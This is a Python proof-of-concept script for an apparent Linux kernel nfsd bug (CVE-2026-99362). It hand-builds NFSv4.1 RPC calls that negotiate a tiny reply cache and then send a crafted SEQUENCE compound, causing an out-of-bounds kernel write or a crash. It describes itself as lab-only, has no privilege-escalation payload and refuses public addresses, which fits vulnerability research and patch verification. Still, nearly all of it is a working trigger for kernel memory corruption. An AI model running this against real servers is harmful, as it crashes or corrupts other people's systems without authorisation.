#!/usr/bin/env python3
"""
NFS2ROOT / CVE-2026-99362 -- trigger PoC for an isolated LAB.

Target: Linux kernel nfsd (NFSv4.1/4.2) vulnerable to the SEQUENCE
reply-cache overflow fixed by "nfsd: preflight SEQUENCE replies before
accepting a slot".

What it does (all over plain RPC/TCP, no exports, no filehandles):
  1. EXCHANGE_ID            -- create an unconfirmed client
  2. CREATE_SESSION         -- negotiate ca_maxresponsesize_cached = 80
                               (== NFSD_MIN_HDR_SEQ_SZ), so every slot gets
                               a zero-length sl_data[] cache
  3. SEQUENCE (cachethis=1) -- solo COMPOUND whose 44-byte tag pads the
                               narrowed reply buffer to exactly 80 bytes;
                               nfsd4_encode_operation() cannot reserve the
                               8 bytes for opnum+status, leaves the operation
                               status at nfs_ok and data_offset at 0, and
                               nfsd4_store_cache_entry() copies the whole
                               80-byte reply into the zero-length slot buffer.

On a vulnerable kernel with KASAN this produces:

  BUG: KASAN: slab-out-of-bounds in read_bytes_from_xdr_buf
  Write of size 80 ... nfsd4_sequence_done ... nfs4svc_encode_compoundres

This is a crash/OOB-write demonstration ONLY. It does not contain a
KASLR bypass, ROP chain, or remote-root payload.

SAFETY: refuses to run against non-loopback targets unless --allow-private
is given, and always refuses public addresses. Use it only against a VM
you own (the QEMU lab in ../lab).
"""

import argparse
import ipaddress
import os
import socket
import struct
import sys

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------
NFS_PROG = 100003
NFS_VERS = 4
PROC_NULL = 0
PROC_COMPOUND = 1

OP_EXCHANGE_ID = 42
OP_CREATE_SESSION = 43
OP_SEQUENCE = 53

SP4_NONE = 0
AUTH_NULL = 0
AUTH_SYS = 1

NFSD_MIN_HDR_SEQ_SZ = 24 + 12 + 44          # 80, see fs/nfsd/nfs4state.c
NFSD_MIN_REQ_HDR_SEQ_SZ = 64
NFSD_MIN_RESP_HDR_SEQ_SZ = 64
CRAFTED_TAG_LEN = 44                        # 24 + 12 + 44 == 80

NFS4ERR = {
    0: "NFS4_OK",
    10003: "NFS4ERR_OP_ILLEGAL",
    10004: "NFS4ERR_NOTSUPP",
    10005: "NFS4ERR_BAD_XDR",
    10006: "NFS4ERR_BADHANDLE",
    10008: "NFS4ERR_NOT_SYNC",
    10013: "NFS4ERR_ACCESS",
    10018: "NFS4ERR_STALE_CLIENTID",
    10020: "NFS4ERR_STALE_STATEID",
    10021: "NFS4ERR_MINOR_VERS_MISMATCH",
    10022: "NFS4ERR_BADSESSION",
    10023: "NFS4ERR_BADSLOT",
    10024: "NFS4ERR_BAD_HIGH_SLOT",
    10025: "NFS4ERR_DEADSESSION",
    10026: "NFS4ERR_CONN_NOT_BOUND_TO_SESSION",
    10027: "NFS4ERR_SEQ_MISORDERED",
    10028: "NFS4ERR_SEQUENCE_POS",
    10029: "NFS4ERR_REQ_TOO_BIG",
    10030: "NFS4ERR_REP_TOO_BIG",
    10031: "NFS4ERR_REP_TOO_BIG_TO_CACHE",
    10032: "NFS4ERR_RETRY_UNCACHED_REP",
    10033: "NFS4ERR_UNSAFE_COMPOUND",
    10040: "NFS4ERR_TOO_MANY_OPS",
    10042: "NFS4ERR_OP_NOT_IN_SESSION",
    10054: "NFS4ERR_CLID_INUSE",
    10063: "NFS4ERR_WRONG_CRED",
    10086: "NFS4ERR_TOOSMALL",
}


def err_name(status):
    return NFS4ERR.get(status, f"nfsstat4={status}")


# ---------------------------------------------------------------------------
# XDR helpers
# ---------------------------------------------------------------------------
def u32(n):
    return struct.pack(">I", n & 0xFFFFFFFF)


def u64(n):
    return struct.pack(">Q", n & 0xFFFFFFFFFFFFFFFF)


def pad4(b):
    return b + b"\x00" * ((4 - len(b) % 4) % 4)


def xdr_opaque(b):
    return u32(len(b)) + pad4(b)


def auth_sys_cred(machine=b"nfs2root", uid=0, gid=0):
    body = u32(0) + xdr_opaque(machine) + u32(uid) + u32(gid) + u32(0)
    return AUTH_SYS, body


class XdrReader:
    def __init__(self, data):
        self.data = data
        self.off = 0

    def take(self, n):
        if self.off + n > len(self.data):
            raise ValueError(f"short XDR: need {n} at {self.off}, have {len(self.data) - self.off}")
        out = self.data[self.off:self.off + n]
        self.off += n
        return out

    def u32(self):
        return struct.unpack(">I", self.take(4))[0]

    def u64(self):
        return struct.unpack(">Q", self.take(8))[0]

    def opaque(self):
        n = self.u32()
        return self.take((n + 3) & ~3)

    def rest(self):
        out = self.data[self.off:]
        self.off = len(self.data)
        return out


# ---------------------------------------------------------------------------
# RPC / NFS plumbing
# ---------------------------------------------------------------------------
class RpcError(Exception):
    pass


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("connection closed by server")
        buf += chunk
    return buf


def recv_record(sock):
    body = b""
    while True:
        mark = struct.unpack(">I", recv_exact(sock, 4))[0]
        body += recv_exact(sock, mark & 0x7FFFFFFF)
        if mark & 0x80000000:
            return body


class NfsClient:
    def __init__(self, host, port, timeout, cred=None, verbose=False):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.cred = cred or auth_sys_cred()
        self.verbose = verbose
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        self.xid = int.from_bytes(os.urandom(4), "big") & 0x7FFFFFFF

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def _send_record(self, payload):
        self.sock.sendall(struct.pack(">I", 0x80000000 | len(payload)) + payload)

    def rpc(self, proc, args):
        self.xid = (self.xid + 1) & 0xFFFFFFFF
        xid = self.xid
        flavor, body = self.cred
        call = (
            u32(xid) + u32(0) + u32(2) + u32(NFS_PROG) + u32(NFS_VERS) + u32(proc)
            + u32(flavor) + xdr_opaque(body)
            + u32(AUTH_NULL) + xdr_opaque(b"")
            + args
        )
        if self.verbose:
            print(f"    RPC call  proc={proc} len={len(call)}\n    {call.hex()}")
        self._send_record(call)
        rep = recv_record(self.sock)
        if self.verbose:
            print(f"    RPC reply len={len(rep)}\n    {rep.hex()}")

        r = XdrReader(rep)
        if r.u32() != xid:
            raise RpcError("xid mismatch")
        if r.u32() != 1:
            raise RpcError("not an RPC reply")
        reply_stat = r.u32()
        if reply_stat != 0:  # MSG_DENIED
            rej = r.u32()
            detail = r.u32() if rej == 1 and r.off + 4 <= len(rep) else None
            raise RpcError(f"RPC denied (reject_stat={rej}, detail={detail})")
        r.u32()               # verifier flavor
        r.opaque()            # verifier body
        accept_stat = r.u32()
        if accept_stat != 0:
            raise RpcError(f"RPC accept_stat={accept_stat}")
        return r.rest()

    def compound(self, minor, tag, ops):
        args = xdr_opaque(tag) + u32(minor) + u32(len(ops)) + b"".join(ops)
        body = self.rpc(PROC_COMPOUND, args)
        r = XdrReader(body)
        status = r.u32()
        reply_tag = r.opaque()
        opcnt = r.u32()
        results = []
        for _ in range(opcnt):
            opnum = r.u32()
            opstatus = r.u32()
            results.append((opnum, opstatus, r.rest()))
        return status, reply_tag, results


def exchange_id(rpc, owner):
    verifier = os.urandom(8)
    args = (
        verifier + xdr_opaque(owner) + u32(0)   # flags: none
        + u32(SP4_NONE) + u32(0)                # state_protect, impl_id count
    )
    status, _, results = rpc.compound(1, b"", [u32(OP_EXCHANGE_ID) + args])
    if status != 0:
        raise RpcError(f"EXCHANGE_ID compound status: {err_name(status)}")
    if not results:
        raise RpcError("EXCHANGE_ID: no operation result")
    opnum, opstatus, body = results[0]
    if opnum != OP_EXCHANGE_ID or opstatus != 0:
        raise RpcError(f"EXCHANGE_ID opnum={opnum} status={err_name(opstatus)}")
    r = XdrReader(body)
    clientid = r.u64()
    seqid = r.u32()
    flags = r.u32()
    return clientid, seqid, flags


def channel_attrs(r, label):
    padsz = r.u32()
    maxreq = r.u32()
    maxresp = r.u32()
    maxcached = r.u32()
    maxops = r.u32()
    maxreqs = r.u32()
    nrdma = r.u32()
    if nrdma == 1:
        r.u32()
    elif nrdma != 0:
        raise ValueError(f"{label}: bad nr_rdma_attrs={nrdma}")
    return {
        "headerpadsz": padsz, "maxreq_sz": maxreq, "maxresp_sz": maxresp,
        "maxresp_cached": maxcached, "maxops": maxops, "maxreqs": maxreqs,
    }


def create_session(rpc, clientid, seqid, maxresp_cached):
    def attrs(cached, maxops, maxreqs):
        return (
            u32(0)                         # headerpadsz
            + u32(4096)                    # maxreq_sz
            + u32(4096)                    # maxresp_sz
            + u32(cached)                  # maxresp_cached  <-- attack value
            + u32(maxops)
            + u32(maxreqs)
            + u32(0)                       # nr_rdma_attrs
        )

    args = (
        u64(clientid) + u32(seqid) + u32(0)     # flags: no backchannel/persist
        + attrs(maxresp_cached, 8, 2)           # fore channel
        + attrs(0, 8, 1)                        # back channel
        + u32(0)                                # callback_prog
        + u32(0)                                # callback_sec_parms: none
    )
    status, _, results = rpc.compound(1, b"", [u32(OP_CREATE_SESSION) + args])
    if status != 0:
        raise RpcError(f"CREATE_SESSION compound status: {err_name(status)}")
    if not results:
        raise RpcError("CREATE_SESSION: no operation result")
    opnum, opstatus, body = results[0]
    if opnum != OP_CREATE_SESSION or opstatus != 0:
        raise RpcError(f"CREATE_SESSION opnum={opnum} status={err_name(opstatus)}")
    r = XdrReader(body)
    sessionid = r.take(16)
    sess_seqid = r.u32()
    flags = r.u32()
    fore = channel_attrs(r, "fore")
    back = channel_attrs(r, "back")
    return sessionid, sess_seqid, flags, fore, back


def trigger_sequence(rpc, sessionid, tag_len):
    tag = (b"NFS2ROOT-LAB-" + b"T" * tag_len)[:tag_len]
    assert len(tag) == tag_len

    seq_args = (
        sessionid
        + u32(1)     # seqid: first sequence for slot 0
        + u32(0)     # slotid
        + u32(0)     # highest_slotid (8 slots => max 7; 0 is accepted here)
        + u32(1)     # cachethis = true -> use maxresp_cached as reply limit
    )
    status, reply_tag, results = rpc.compound(
        1, tag, [u32(OP_SEQUENCE) + seq_args]
    )
    return status, reply_tag, results


# ---------------------------------------------------------------------------
# Safety gate
# ---------------------------------------------------------------------------
def check_target(host, allow_private):
    try:
        infos = socket.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        sys.exit(f"[!] cannot resolve {host}: {exc}")
    for info in infos:
        addr = ipaddress.ip_address(info[4][0].split("%")[0])
        if addr.is_loopback:
            continue
        if allow_private and (addr.is_private or addr.is_link_local):
            continue
        sys.exit(
            f"[!] refusing {addr}: this PoC only runs against loopback "
            f"(or private lab networks with --allow-private)."
        )


def main():
    ap = argparse.ArgumentParser(
        description="NFS2ROOT (CVE-2026-99362) trigger for an isolated lab")
    ap.add_argument("host", nargs="?", default="127.0.0.1")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--timeout", type=float, default=8.0)
    ap.add_argument("--maxresp-cached", type=int, default=NFSD_MIN_HDR_SEQ_SZ,
                    help="ca_maxresponsesize_cached to negotiate (default: 80)")
    ap.add_argument("--tag-len", type=int, default=CRAFTED_TAG_LEN,
                    help="COMPOUND tag length (default: 44)")
    ap.add_argument("--allow-private", action="store_true",
                    help="allow RFC1918/link-local lab addresses")
    ap.add_argument("--no-trigger", action="store_true",
                    help="stop after CREATE_SESSION; never send the OOB trigger")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()

    check_target(args.host, args.allow_private)

    print(f"[*] target {args.host}:{args.port} (NFSv4.1)")
    print(f"[*] negotiating ca_maxresponsesize_cached = {args.maxresp_cached}")
    print(f"[*] crafted COMPOUND tag length          = {args.tag_len}")
    print(f"[*] reply bytes before SEQUENCE encode    = "
          f"24 (RPC) + 4 (status) + 4 (taglen) + {args.tag_len} (tag) + 4 (opcnt)"
          f" = {24 + 12 + args.tag_len}")
    print(f"[*] SEQUENCE encoding needs 8 (opnum+status) + 36 (result) bytes")
    if 24 + 12 + args.tag_len > args.maxresp_cached:
        print(f"[!] tag too long: reply headers exceed the negotiated limit; "
              f"xdr_restrict_buflen() will fail and the bug is NOT reached.")
    else:
        free = args.maxresp_cached - (24 + 12 + args.tag_len)
        print(f"[*] space left after headers              = {free} bytes "
              f"(< 8 makes encode_operation fail exactly as needed)")

    rpc = NfsClient(args.host, args.port, args.timeout, verbose=args.verbose)
    try:
        owner = b"nfs2root-demo-" + os.urandom(6).hex().encode()
        clientid, ex_seqid, flags = exchange_id(rpc, owner)
        print(f"[+] EXCHANGE_ID ok: clientid=0x{clientid:016x} seqid={ex_seqid}")

        sessionid, sess_seqid, sflags, fore, back = create_session(
            rpc, clientid, ex_seqid, args.maxresp_cached)
        print(f"[+] CREATE_SESSION ok: sessionid={sessionid.hex()}")
        print(f"    server fore attrs: maxreq_sz={fore['maxreq_sz']} "
              f"maxresp_sz={fore['maxresp_sz']} "
              f"maxresp_cached={fore['maxresp_cached']} "
              f"maxops={fore['maxops']} maxreqs={fore['maxreqs']}")
        if fore["maxresp_cached"] != args.maxresp_cached:
            print(f"[!] server clamped maxresp_cached to {fore['maxresp_cached']}")

        if args.no_trigger:
            print("[*] --no-trigger: stopping before the crafted SEQUENCE")
            return 0

        print(f"[*] sending crafted SEQUENCE (tag={args.tag_len}B, cachethis=1)")
        try:
            status, reply_tag, results = trigger_sequence(
                rpc, sessionid, args.tag_len)
            print(f"[*] compound status={err_name(status)} "
                  f"reply_tag_len={len(reply_tag)} op_results={len(results)}")
            if not results:
                print("[!] truncated reply (no operation result) -- expected: "
                      "the server never encoded the SEQUENCE result")
        except (ConnectionError, socket.timeout, RpcError, ValueError) as exc:
            print(f"[!] incomplete reply: {exc}")
            print("    expected: the vulnerable encode path stopped before "
                  "writing the SEQUENCE result (or the kernel panicked)")
    finally:
        rpc.close()

    print()
    print("[*] done. On the vulnerable lab kernel check the serial console for:")
    print("    BUG: KASAN: slab-out-of-bounds in read_bytes_from_xdr_buf")
    print("    Write of size 80 ... nfsd4_sequence_done ... nfs4svc_encode_compoundres")
    return 0


if __name__ == "__main__":
    sys.exit(main())
